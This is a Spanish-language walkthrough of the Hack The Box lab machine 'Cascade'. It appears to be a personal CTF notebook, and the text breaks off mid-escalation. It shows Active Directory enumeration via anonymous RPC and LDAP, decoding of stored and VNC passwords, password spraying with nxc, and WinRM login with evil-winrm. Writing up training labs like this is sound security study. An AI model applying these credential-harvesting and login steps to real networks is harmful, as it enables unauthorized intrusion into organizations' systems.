---
hidden: true
icon: microsoft
---

# Cascade

{% embed url="https://app.hackthebox.com/machines/Cascade" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

## Reconnaissance&#x20;

creation espace de travail&#x20;

{% code overflow="wrap" %}
```bash
ping -c 1 10.129.8.2

mkdir {nmap,content,scripts,exploit}
settarget Cascade 10.129.8.2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1789).png" alt=""><figcaption></figcaption></figure>

nmap scan

ports

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.8.2 -oG allPorts
```
{% endcode %}

vemos los puertos estos abiertos&#x20;

53,88,135,139,389,445,636,3268,3269,5985,49154,49155,49157,49158,49165

<figure><img src="../../.gitbook/assets/image (1790).png" alt=""><figcaption></figcaption></figure>

scan versiones de puertos

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,88,135,139,389,445,636,3268,3269,5985,49154,49155,49157,49158,49165 10.129.8.2 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1791).png" alt=""><figcaption></figcaption></figure>

vamos el dominio cascade.local que ponemos en el etc hosts&#x20;

{% code overflow="wrap" %}
```bash
echo '10.129.8.2 cascade.local' >> /etc/hosts
```
{% endcode %}

nos podemos conectar con rpc client y enumerar usuarios&#x20;

{% code overflow="wrap" %}
```bash
rpcclient -U '' -N "10.129.8.2"

enumdomusers
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1793).png" alt=""><figcaption></figcaption></figure>

y recueprarmos todos estos

{% code overflow="wrap" %}
```bash
CascGuest
arksvc
s.smith
r.thompson
util
j.wakefield
s.hickson
j.goodhand
a.turnbull
e.crowe
b.hanson
d.burman
BackupSvc
j.allen
i.croft
```
{% endcode %}

y los grupso son estos

{% code overflow="wrap" %}
```bash
enumdomgroups
```
{% endcode %}

{% code overflow="wrap" %}
```bash
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Group Policy Creator Owners] rid:[0x208]
group:[DnsUpdateProxy] rid:[0x44f]
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1794).png" alt=""><figcaption></figcaption></figure>

vamos a enumerar el nombre del host del dc&#x20;

{% code overflow="wrap" %}
```bash
dsr_getdcname cascade.local
```
{% endcode %}

y vemos que es CASC-DC1.cascade.local lo ponemos en el etc hosts&#x20;

<figure><img src="../../.gitbook/assets/image (1792).png" alt=""><figcaption></figcaption></figure>

vamos a enumerar con ldap search ya que nos podemos conectar con anonymous y lo exportamos todo a un ficherito txt y a que como podemos ver contiede mas de 6343 linias&#x20;

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://cascade.local -b "dc=cascade,dc=local" > ldapinfo.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1795).png" alt=""><figcaption></figcaption></figure>

y aqui vamos a filtrar con nano por informacion de los usuarios Usando la palabra "userPrincipalName" para ver si podemos ver un pelin mas de informacion de los usuarios&#x20;

<figure><img src="../../.gitbook/assets/image (1796).png" alt=""><figcaption></figcaption></figure>

y vemos que el usuario ryan tiene una info mas que pone&#x20;

{% code overflow="wrap" %}
```bash
cascadeLegacyPwd: clk0bjVldmE=
```
{% endcode %}

esta cadena en base64 pone lo siguiente es una contraseña&#x20;

{% code overflow="wrap" %}
```bash
echo 'clk0bjVldmE=' | base64 -d; echo

rY4n5eva
```
{% endcode %}

tenemos el usuario ryan

{% code overflow="wrap" %}
```bash
ryan
rY4n5evay
```
{% endcode %}

y vemos que por smb la contraseña es valida

{% code overflow="wrap" %}
```bash
nxc smb 10.129.8.2 -u 'r.thompson' -p 'rY4n5eva'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1797).png" alt=""><figcaption></figcaption></figure>

pero no pertene al grupo winrm

y vamos a enumerar a smbmap

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.8.2 -u 'r.thompson' -p 'rY4n5eva'
```
{% endcode %}

y vemos que tneemos acceosible los disk&#x20;

* Data
* NETLOGON
* print$
* SYSVOL

<figure><img src="../../.gitbook/assets/image (1799).png" alt=""><figcaption></figcaption></figure>

nos conectamos scon smbclient y dentro de data tenemos varias carpetas&#x20;

{% code overflow="wrap" %}
```bash
smbclient //10.129.8.2/Data/ -U 'r.thompson%rY4n5eva'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1800).png" alt=""><figcaption></figcaption></figure>

y dentr de estas solo tenemos eacceos a la carpeta IT que dentro hay otras carpteas con estos archivos&#x20;

{% code overflow="wrap" %}
```bash
.
├── Email
│   └── Meeting_Notes_June_2018.html
├── Logs
│   ├── ArkAdRecycleBin.log
│   └── dcdiag.log
└── Temp
    └── VNC Install.reg
```
{% endcode %}

el archvi HTML dice lo siguiente

> From: Steve Smith
>
> To: IT (Internal)
>
> Sent: 14 June 2018 14:07
>
> Subject: Meeting Notes
>
> For anyone that missed yesterday’s meeting (I’m looking at you Ben). Main points are below:
>
> \-- New production network will be going live on Wednesday so keep an eye out for any issues.
>
> \-- We will be using a temporary account to perform all tasks related to the network migration and this account will be deleted at the end of 2018 once the migration is complete. This will allow us to identify actions related to the migration in security logs etc. Username is TempAdmin (password is the same as the normal admin account password).
>
> \-- The winner of the “Best GPO” competition will be announced on Friday so get your submissions in soon.
>
> Steve

y nos esta diciendo que hay un usuario tempadmin y que la contrasñea es la misma que la normll admin&#x20;

<figure><img src="../../.gitbook/assets/image (1803).png" alt=""><figcaption></figcaption></figure>

y vemos que en el archivo VNC\ Install.reg hay una password en hexadecimal

{% code overflow="wrap" %}
```
"Password"=hex:6b,cf,2a,4b,6e,5a,ca,0f
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1811).png" alt=""><figcaption></figcaption></figure>

para descryptar esta contraseña usaremos de tipoo vnc usaremos

{% embed url="https://keydecryptor.com/decryption-tools/vnc" %}

y nos sacada esta contraseña

* sT333ve2

<figure><img src="../../.gitbook/assets/image (1818).png" alt=""><figcaption></figcaption></figure>

y entonces vamos a ver si esta contraseña pertenece a alguien de los users

{% code overflow="wrap" %}
```bash
nxc smb 10.129.8.2 -u users -p 'sT333ve2' --continue-on-success
```
{% endcode %}

y corresponde a s.smith

<figure><img src="../../.gitbook/assets/image (1826).png" alt=""><figcaption></figcaption></figure>

y vemos queesta al grupo remote management users y nos conectamos&#x20;

{% code overflow="wrap" %}
```bash
nxc winrm 10.129.8.2 -u 's.smith' -p 'sT333ve2'

evil-winrm -i 10.129.8.2 -u 's.smith' -p 'sT333ve2' 
```
{% endcode %}

flag users

<figure><img src="../../.gitbook/assets/image (1827).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

vemos que ahora con este usuario pro smb tenemos el acceso de leer audit&#x20;

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.8.2 -u 's.smith' -p 'sT333ve2' 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1829).png" alt=""><figcaption></figcaption></figure>

nos conectamos&#x20;

{% code overflow="wrap" %}
```bash
smbclient //10.129.8.2/Audit$ -U 's.smith%sT333ve2'
```
{% endcode %}

y hay todo estos archivos&#x20;

<figure><img src="../../.gitbook/assets/image (1832).png" alt=""><figcaption></figcaption></figure>

dentro de db hay un arcgivos Audit.db que vamos a abrir con slqi3

{% code overflow="wrap" %}
```bash
sqlite3 Audit.db
```
{% endcode %}

vamos a listar las tablas&#x20;

{% code overflow="wrap" %}
```bash
.tables
```
{% endcode %}

y vemos&#x20;

{% code overflow="wrap" %}
```bash
DeletedUserAudit  
Ldap              
Misc
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1833).png" alt=""><figcaption></figcaption></figure>

si listamos el esquema

{% code overflow="wrap" %}
```bash
.schema

CREATE TABLE IF NOT EXISTS "Ldap" (
	"Id"	INTEGER PRIMARY KEY AUTOINCREMENT,
	"uname"	TEXT,
	"pwd"	TEXT,
	"domain"	TEXT
);
CREATE TABLE sqlite_sequence(name,seq);
CREATE TABLE IF NOT EXISTS "Misc" (
	"Id"	INTEGER PRIMARY KEY AUTOINCREMENT,
	"Ext1"	TEXT,
	"Ext2"	TEXT
);
CREATE TABLE IF NOT EXISTS "DeletedUserAudit" (
	"Id"	INTEGER PRIMARY KEY AUTOINCREMENT,
	"Username"	TEXT,
	"Name"	TEXT,
	"DistinguishedName"	TEXT
);
```
{% endcode %}

en DeletedUserAudit hay lo siguiente

{% code overflow="wrap" %}
```bash
6|test|Test
DEL:ab073fb7-6d91-4fd1-b877-817b9e1b0e6d|CN=Test\0ADEL:ab073fb7-6d91-4fd1-b877-817b9e1b0e6d,CN=Deleted Objects,DC=cascade,DC=local
7|deleted|deleted guy
DEL:8cfe6d14-caba-4ec0-9d3e-28468d12deef|CN=deleted guy\0ADEL:8cfe6d14-caba-4ec0-9d3e-28468d12deef,CN=Deleted Objects,DC=cascade,DC=local
9|TempAdmin|TempAdmin
DEL:5ea231a1-5bb4-4917-b07a-75a57f4c188a|CN=TempAdmin\0ADEL:5ea231a1-5bb4-4917-b07a-75a57f4c188a,CN=Deleted Objects,DC=cascade,DC=local
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1834).png" alt=""><figcaption></figcaption></figure>

y vemos que en la tabla ldap hay un usuario arksvc con una password

{% code overflow="wrap" %}
```
1|ArkSvc|BQO5l5Kj9MdErXx6Q6AGOw==|cascade.local
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1835).png" alt=""><figcaption></figcaption></figure>
